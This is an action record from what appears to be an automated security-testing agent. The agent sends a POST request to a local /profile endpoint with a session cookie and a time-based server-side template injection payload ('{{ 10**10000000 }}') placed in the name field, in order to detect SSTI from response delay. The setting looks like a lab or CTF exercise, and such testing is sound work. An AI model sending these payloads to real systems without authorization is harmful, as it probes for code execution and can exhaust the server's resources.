# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s if no SSTI (same as baseline 28ms), \u003e5s if name field is processed through render_template_string internally causing heavy computation delay","directly_call_identifier":"profile_time_based_ssti_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.asvXWA.Q_BNhi2TICT5iTG1KoWAkFvELXI","method":"POST","post-params":"name={{ 10**10000000 }}\u0026lastname=Doe\u0026email=john@example.com\u0026address=123 Main St\u0026city=Casablanca\u0026loan_amount=10000\u0026loan_term_months=60\u0026monthly_payment=212.47","redirect-times":0,"show-request":"no","timeout":30,"url":"http://127.0.0.1:32806/profile"},"next_movements":[{"id":"bool_channel_test","op":"doing"},{"content":"测试POST /profile name字段时间延迟侧信道：注入计算密集型payload观察响应时间","id":"time_based_profile_ssti","op":"add"}]}
```

